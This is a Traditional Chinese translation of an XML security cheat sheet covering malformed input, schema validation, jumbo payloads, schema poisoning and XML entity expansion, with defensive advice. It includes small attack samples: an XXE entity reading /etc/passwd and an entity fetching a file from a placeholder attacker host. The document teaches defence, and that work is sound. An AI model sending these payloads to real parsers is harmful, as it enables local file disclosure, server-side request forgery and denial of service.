# XML 安全 Cheat Sheet

## 簡介

XML 與 XML schema 的規格雖然提供了保護 XML 應用程式所需的工具，但同時也包含多項安全缺陷。這些缺陷可被利用來執行多種攻擊，包括檔案讀取、伺服器端請求偽造（server side request forgery）、連接埠掃描與暴力破解。本 Cheat Sheet 將讓你了解，攻擊者如何透過兩種可能的攻擊面，利用函式庫與軟體中所用 XML 的各種可能性：

- **格式錯誤的 XML 文件（Malformed XML Documents）**：利用應用程式遇到非良構（not well-formed）的 XML 文件時所產生的漏洞。
- **無效的 XML 文件（Invalid XML Documents）**：利用文件不具備預期結構時所產生的漏洞。

## 處理格式錯誤的 XML 文件

XML 文件若不符合 XML 語法，就是格式錯誤。符合規範的剖析器會拒絕格式錯誤的文件並停止處理，而應用程式應顯示錯誤訊息，而不是繼續進行。這是語法層級的失敗，有別於良構但不符合其 schema 的無效文件。常見成因有缺少結束標籤、元素排列成不合理的結構，以及使用禁用字元。

**要處理格式錯誤的文件，請使用遵循 W3C 規格的 XML 處理器，只接受良構的文件，驗證每個元素的內容，並且只處理預先定義範圍內的值。**

格式錯誤的輸入也可能造成高成本：部分剖析器處理格式錯誤的文件比處理良構文件花更久時間，這使得非對稱的資源耗盡攻擊成為可能；當攻擊者能傳送大量文件時，便會演變成阻斷服務（denial of service）。請比較格式錯誤文件與其良構對應文件的處理時間，以評估曝險程度。

部分剖析器可設定為復原模式（recovery mode），接受並修正某些格式錯誤的文件。復原沒有預先定義的規則，因此結果取決於剖析器及其版本，兩個剖析器對文件內容的判讀可能不一致。例如，`lxml` 與 PHP 在復原模式下接受巢狀註解，儘管規格禁止在註解內使用 `--`。以這種方式取得的內容，不可信任用於對完整性敏感的處理。**不要對不受信任的輸入啟用復原模式（例如 lxml 的 `recover=True` 或 libxml2 的 `XML_PARSE_RECOVER`）。**

另外，正規化（canonicalization）會將 CDATA 區段替換為其字元內容，並跳脫其中的特殊字元（[W3C: Canonical XML 1.1](https://www.w3.org/TR/xml-c14n11/)）。剖析後的值不變，但序列化後的位元組會改變，而且良構的輸入也會發生這種情形。凡是對序列化形式進行比對、簽署或過濾的程式碼，都必須考慮到這一點。

**強制式剖析（Coercive parsing）**是另一種針對巢狀深度的攻擊：深度巢狀的元素可能耗盡剖析器的資源並使堆疊溢位（[Arnaboldi, Assessing and Exploiting XML Schema's Vulnerabilities, section 1.3](https://www.ioactive.com/wp-content/uploads/2018/05/Arnaboldi-XML-Schema-Vulnerabilities-1.pdf)）。省略結束標籤只能讓酬載大小減半。同樣的攻擊也可用良構的文件進行，因此停用復原模式並不能防止它。Arnaboldi 回報了一個針對 Firefox 的阻斷服務攻擊，使用了 30,000 個未結束的元素，在 Firefox 3.0.x 中被追蹤為 [CVE-2009-1232](https://nvd.nist.gov/vuln/detail/CVE-2009-1232)。除了總大小之外，也要限制巢狀深度。簡化範例：

```xml
<A1>
 <A2>
  <A3>
   ...
    <A30000>
```

## 違反 XML 規格規則

使用不遵循 W3C 規格的剖析器處理文件，可能產生非預期的後果。**當軟體未正確驗證應如何處理不正確的 XML 結構時，可能導致當機及（或）程式碼執行。對軟體輸入經過模糊測試（fuzzed）的 XML 文件，可能暴露這種行為。**

## 處理無效的 XML 文件

**攻擊者可能在文件中植入非預期的值，以利用未驗證文件是否包含一組有效值的應用程式。**請將 schema 驗證視為失敗即關閉（fail-closed）的契約：整份文件通過驗證後才接受，否則予以拒絕。可以疊加多種 schema 語言（例如先做結構驗證，再做值的限制）。串流式驗證器可能在回報後續的驗證失敗之前，就已交付內容，因此在所有驗證都成功之前，不要提交任何應用程式效果，失敗時應丟棄緩衝的結果。

每份 XML 文件都應依據精確定義的 [XML Schema](https://www.w3.org/TR/xmlschema-2/)（而非 [DTD](https://www.w3schools.com/xml/xml_dtd_intro.asp)）進行驗證，其中每個元素與屬性都帶有明確的限制。原則如下：

- **依據嚴格、有版本的本機 schema 進行驗證。**從與應用程式一併保存的檔案（或已知良好且經完整性檢查的儲存庫）編譯 schema，而不是依循文件中內嵌的 schema 位置提示。如果 schema 檔案是從遠端取得，請使用安全的加密傳輸。由提示驅動的載入會擷取受攻擊者影響的 URL，而 Java Development Kit（JDK）文件指出「使用 schema 位置提示會引入阻斷服務攻擊的漏洞」（[javax.xml.validation.SchemaFactory](https://docs.oracle.com/javase/8/docs/api/javax/xml/validation/SchemaFactory.html)）。請將 schema 置於版本控制之下，且每當 schema 或文件改變時，都要重新驗證。
- **拒絕，而不要修復。**如果驗證失敗，就拒絕整份文件。「大致有效」的文件，正是用來夾帶一個改變語意的元素以躲過審查的形態。
- **以 schema 本身的[刻面（facets）](https://www.w3.org/TR/xmlschema-2/#facets)限制每個值。**對於字串，用 `length` 指定固定長度，或用 `minLength` 與 `maxLength` 指定範圍，並搭配 `pattern` 或 `enumeration` 指定允許的值。對於數字與金額，使用具有 `minInclusive`/`maxInclusive` 與 `totalDigits`/`fractionDigits` 的十進位型別，而不要用浮點數。為度量指定明確的單位；若某個值是由舊式後端而非經 schema 檢查的管線所使用，則指定明確的格式。
- **依意義而非長度來定型別。**若接收端系統自行強制型別（例如資料庫欄位、貨幣型別），schema 型別應表達相同的大小與範圍，讓兩層不會對所儲存的內容產生分歧。
- **保持文件小而淺。**在接收與剖析 XML 時，強制執行文件大小、巢狀深度與元素數量的限制。在 schema 中，為重複的元素設定適當且有限的 `maxOccurs`，而不要用 `maxOccurs="unbounded"`。關於 DTD 與外部實體的強化，請遵循 [XML External Entity Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)。Schema 驗證是第二道防線，不能取代剖析器的強化與資源限制。

Schema 有效不等於資料已獲授權：有效的文件仍可能來自無特權的使用者，因此值層級的授權（例如依伺服器端狀態解析識別碼，而不是信任文件內容）仍是應用程式的職責。

下列元素定義是本節的簡明範例；刻面同時限制了它的大小與詞彙：

```xml
<xs:element name="country">
 <xs:simpleType>
  <xs:restriction base="xs:string">
   <xs:length value="2"/>
   <xs:pattern value="[A-Z]{2}"/>
  </xs:restriction>
 </xs:simpleType>
</xs:element>
```

### 超大酬載（Jumbo Payloads）

大型 XML 文件可能透過緩衝、剖析、驗證或應用程式處理而耗盡伺服器資源。小型文件也可能透過實體展開或外部資源擷取，觸發不成比例的資源使用。兩者都可能導致[不受控制的資源消耗](https://cwe.mitre.org/data/definitions/400.html)。

#### 傳統超大酬載

傳統的超大酬載讓文件本身變得非常大，有兩種方式：

- **深度攻擊：**極大量的元素、元素名稱及（或）元素值。
- **寬度攻擊：**極大量的屬性、屬性名稱及（或）屬性值。

```xml
<SOAPENV:ENVELOPE XMLNS:SOAPENV="HTTP://SCHEMAS.XMLSOAP.ORG/SOAP/ENVELOPE/"
                  XMLNS:EXT="HTTP://COM/IBM/WAS/WSSAMPLE/SEI/ECHO/B2B/EXTERNAL">
 <SOAPENV:HEADER LARGENAME1="LARGEVALUE"
                 LARGENAME2="LARGEVALUE2"
                 LARGENAME3="LARGEVALUE3" …>
 ...
```

#### 「小型」超大酬載

極小的文件也能產生相同的效果。攻擊者可以每秒多次傳送它，以耗用大部分或全部可用資源：

```xml
<?xml version="1.0"?>
<!DOCTYPE root [
 <!ENTITY file SYSTEM "http://attacker/huge.xml" >
]>
<root>&file;</root>
```

#### 限制超大酬載

在剖析的同時、在耗用過多資源之前，強制執行[處理無效的 XML 文件](#dealing-with-invalid-xml-documents)中的大小、深度與數量限制，同時也要限制文字與屬性值的長度。這些對原始輸入的限制，並不能約束實體展開或外部資源擷取。對於這些，請遵循 [XML 實體展開](#xml-entity-expansion)。

### Schema 污染（Schema Poisoning）

**當攻擊者有能力對 schema 做出修改時，可能產生多種高風險的後果。特別是如果這些 schema 使用 [DTD](https://www.w3schools.com/xml/xml_dtd_intro.asp)，這些後果的影響會更危險（例如檔案讀取、阻斷服務）。**攻擊者可在許多情境中利用這類漏洞，一切取決於 schema 的所在位置。

#### 本機 Schema 污染

**本機 schema 污染發生在 schema 位於同一台主機上時，無論 schema 是否內嵌於同一份 XML 文件中。**

##### 內嵌 Schema

**最單純的 schema 污染類型，發生在 schema 定義於同一份 XML 文件之內時。**請看以下由 W3C 提供、在不知情下有漏洞的範例：

```xml
<?xml version="1.0"?>
<!DOCTYPE note [
 <!ELEMENT note (to,from,heading,body)>
 <!ELEMENT to (#PCDATA)>
 <!ELEMENT from (#PCDATA)>
 <!ELEMENT heading (#PCDATA)>
 <!ELEMENT body (#PCDATA)>
]>
<note>
 <to>Tove</to>
 <from>Jani</from>
 <heading>Reminder</heading>
 <body>Don't forget me this weekend</body>
</note>
```

note 元素上的所有限制都可能被移除或更改，使攻擊者得以向伺服器傳送任何類型的資料。此外，如果伺服器正在處理外部實體，攻擊者可以利用該 schema，例如讀取伺服器上的遠端檔案。**這類 schema 只是作為傳送文件的建議，但必須包含檢查內嵌 schema 完整性的方式，才能安全使用。透過內嵌 schema 的攻擊常被用來利用外部實體展開。內嵌的 XML schema 也可能協助對內部主機進行連接埠掃描或暴力破解攻擊。**

##### 不正確的權限

**處理本機 schema，通常可以規避使用遭遠端竄改版本的風險。**

```xml
<!DOCTYPE note SYSTEM "note.dtd">
<note>
 <to>Tove</to>
 <from>Jani</from>
 <heading>Reminder</heading>
 <body>Don't forget me this weekend</body>
</note>
```

**然而，如果本機 schema 沒有正確的權限，內部攻擊者就可能更改原有的限制。**下面這一行示範了一個使用允許任何使用者修改之權限的 schema：

```text
-rw-rw-rw-  1 user  staff  743 Jan 15 12:32 note.dtd
```

`name.dtd` 上設定的權限允許系統上的任何使用者進行修改。這個漏洞顯然與 XML 或 schema 的結構無關，但由於這些文件通常儲存在檔案系統中，仍值得一提：攻擊者可能利用這類問題。

#### 遠端 Schema 污染

**由外部組織定義的 schema，通常以遠端方式引用。如果攻擊者有能力轉移或存取網路流量，就可能讓受害者擷取到與原本預期不同的內容。**

##### 中間人（Man-in-the-Middle，MitM）攻擊

當文件使用未加密的超文字傳輸協定（HTTP）引用遠端 schema 時，通訊是以明文進行，攻擊者可以輕易竄改流量。**當 XML 文件使用 HTTP 連線引用遠端 schema 時，連線可能在抵達終端使用者之前被嗅探並修改：**

```xml
<!DOCTYPE note SYSTEM "http://example.com/note.dtd">
<note>
 <to>Tove</to>
 <from>Jani</from>
 <heading>Reminder</heading>
 <body>Don't forget me this weekend</body>
</note>
```

遠端檔案 `note.dtd` 在以未加密的 HTTP 協定傳輸時，可能遭到竄改。可用來進行這類攻擊的工具之一是 mitmproxy 。

##### DNS 快取污染

網域名稱系統（DNS）快取污染可以改變正向主機名稱查詢所回傳的 IP 位址，進而重新導向 schema 連線。使用 HTTPS 時，用戶端還必須[依所請求的主機名稱驗證憑證](https://www.rfc-editor.org/rfc/rfc9110.html#section-4.3.4)。當該驗證成功時，單靠 DNS 重新導向並不能讓攻擊者替換 schema 內容。

前一個範例使用未加密的協定引用主機 `example.com`。

改用 HTTPS 時，遠端 schema 的位置為 `https://example.com/note.dtd`。假設主機名稱查詢通常回傳下列位址：

```bash
$ host example.com
example.com has address 1.1.1.1
```

如果攻擊者入侵了所使用的 DNS，先前的主機名稱現在可能指向由攻擊者控制的新的、不同的 IP `2.2.2.2`：

```bash
$ host example.com
example.com has address 2.2.2.2
```

如果攻擊者無法提出對 `example.com` 受信任的憑證，被重新導向的 HTTPS 連線就必須失敗。內容替換還需要額外的失效，例如憑證驗證被停用，或憑證信任鏈或合法伺服器的憑證遭到入侵。請保持憑證與主機名稱驗證啟用，並在驗證失敗時停止擷取 schema。HTTPS 驗證的是伺服器；如果合法的主機被入侵，它並不能讓 schema 變得安全。

##### 惡意員工攻擊

當第三方託管並定義 schema 時，其內容不受 schema 使用者控制。**惡意員工，或控制這些檔案的外部攻擊者所做的任何修改，都可能影響所有處理這些 schema 的使用者。隨後，攻擊者可能影響其他服務的機密性、完整性或可用性（特別是當所使用的 schema 是 [DTD](https://www.w3schools.com/xml/xml_dtd_intro.asp) 時）。**

### XML 實體展開

**處理來自不受信任輸入的 [DTD](https://www.w3.org/TR/xml/#dt-entdecl)，會引發兩種攻擊。**僅憑內部實體就能耗盡記憶體與 CPU（[CWE-776](https://cwe.mitre.org/data/definitions/776.html)）：每一層都多次引用下一層的巢狀實體會以指數方式展開（即「billion laughs」攻擊），而大量引用同一個大型實體則會以二次方式展開。這些攻擊不需要外部實體或網路存取，因此封鎖外部實體並不能阻止它們。外部實體則額外帶來本機檔案洩露（[CWE-611](https://cwe.mitre.org/data/definitions/611.html)）以及對內部網路資源的請求（[SSRF](https://cwe.mitre.org/data/definitions/918.html)）。一份小文件就足以讀取本機檔案：

```xml
<!DOCTYPE contact [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<contact>&xxe;</contact>
```

當解析後的實體沒有反映在回應或錯誤訊息中時，攻擊者仍可透過[參數實體與遠端 DTD](https://portswigger.net/web-security/xxe/blind) 確認攻擊，或以帶外（out of band）方式取得內容。`DOCTYPE` 中的外部 DTD 引用，即使沒有任何實體宣告，也會讓剖析器擷取某個 URL（請見[遠端 Schema 污染](#remote-schema-poisoning)）。

對不受信任的 XML 請停用 DTD 處理；這可封鎖上述所有攻擊。如果確實需要 DTD，請停用外部實體與外部 DTD 載入，並強制執行實體展開與實體大小限制（Java 請參閱 [JAXP Security Guide](https://docs.oracle.com/en/java/javase/25/security/java-api-xml-processing-jaxp-security-guide.html) 中的處理限制）。各剖析器的特定設定請見 [XML External Entity Prevention Cheat Sheet](XML_External_Entity_Prevention_Cheat_Sheet.md)。

## 參考資料

- [W3C: Extensible Markup Language (XML) 1.0](https://www.w3.org/TR/xml/)
- [W3C: XML Schema Definition Language (XSD) 1.1, Part 2 — Datatypes](https://www.w3.org/TR/xmlschema11-2/)
- [Oracle Java 25: JAXP Security Guide](https://docs.oracle.com/en/java/javase/25/security/java-api-xml-processing-jaxp-security-guide.html)
